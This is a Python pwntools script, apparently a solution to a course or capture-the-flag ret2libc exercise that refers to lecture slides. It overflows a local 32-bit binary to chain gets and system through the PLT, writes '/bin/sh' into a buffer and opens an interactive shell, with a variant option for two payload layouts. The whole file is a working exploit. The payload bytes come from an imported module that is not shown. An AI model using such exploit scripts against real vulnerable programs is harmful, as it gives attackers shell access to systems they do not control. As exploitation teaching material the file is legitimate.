#!/usr/bin/env python3
"""ret2libc2: call gets(buf2), balance its return, then system(buf2) with "/bin/sh".

The default is solution (1) from slide 54: the pop ebx; ret gadget consumes the
argument word left by gets.  --variant direct uses solution (2), slide 57.
"""
import argparse
from pathlib import Path

from pwn import *

import payloads


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--variant", choices=("pop", "direct"), default="pop")
    args = parser.parse_args()
    context.log_level = "info"
    context.arch = "i386"
    target = Path(__file__).resolve().parent.parent / payloads.RET2LIBC2_TARGET
    payload = payloads.build_ret2libc2(args.variant)
    log.info("target=%s variant=%s payload=%d bytes", target, args.variant, len(payload))
    log.info("gets@plt=%#x system@plt=%#x buf2=%#x",
             payloads.RET2LIBC2_GETS_PLT, payloads.RET2LIBC2_SYSTEM_PLT, payloads.RET2LIBC2_BUF2)
    sh = process([str(target)])
    sh.sendline(payload)
    sh.sendline(b"/bin/sh")
    sh.interactive()


if __name__ == "__main__":
    main()
